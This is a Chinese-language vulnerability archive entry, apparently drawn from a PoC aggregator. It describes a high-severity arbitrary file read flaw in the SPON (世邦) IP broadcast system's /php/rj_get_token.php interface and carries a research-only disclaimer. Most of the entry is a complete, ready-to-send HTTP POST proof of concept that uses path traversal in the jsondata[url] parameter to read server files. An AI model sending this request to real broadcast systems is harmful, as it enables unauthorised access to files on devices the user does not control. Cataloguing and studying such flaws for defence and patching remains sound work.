---
title: 世邦IP广播系统 /php/rj_get_token.php 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 世邦IP广播系统
published: '2024-03-29'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b784cebb-7f3a-474d-b074-9e0ef9265cce
biupoc_url: https://poc.biu.life/ti/T5sOvgmE1b2tajWkqMEYmWJFuEeNR16GbLony8ZDTNTRXpsXQywurDNAvwO-Khqmomq1E3lGIjvRDr6Lwh42qHrD2anOFpWDMMeCC5DZhbzN8FXgzJrHwoFB-YArSw
references: []
---

# 世邦IP广播系统 /php/rj_get_token.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T5sOvgmE1b2tajWkqMEYmWJFuEeNR16GbLony8ZDTNTRXpsXQywurDNAvwO-Khqmomq1E3lGIjvRDr6Lwh42qHrD2anOFpWDMMeCC5DZhbzN8FXgzJrHwoFB-YArSw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：世邦IP广播系统
- **收录日期**：2024-03-29
- **PoC 状态**：Public

## 描述

世邦IP广播系统 /php/rj_get_token.php接口 存在任意文件读取

## PoC

```http
POST /php/rj_get_token.php HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 32
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1944.0 Safari/537.36

jsondata[url]=../php/getjson.php
```

独立文件：[`pocs/2024/2024_世邦ip广播系统-php-rj-get-token-php-任意文件读取漏洞.http`](../../pocs/2024/2024_世邦ip广播系统-php-rj-get-token-php-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b784cebb-7f3a-474d-b074-9e0ef9265cce
- 无
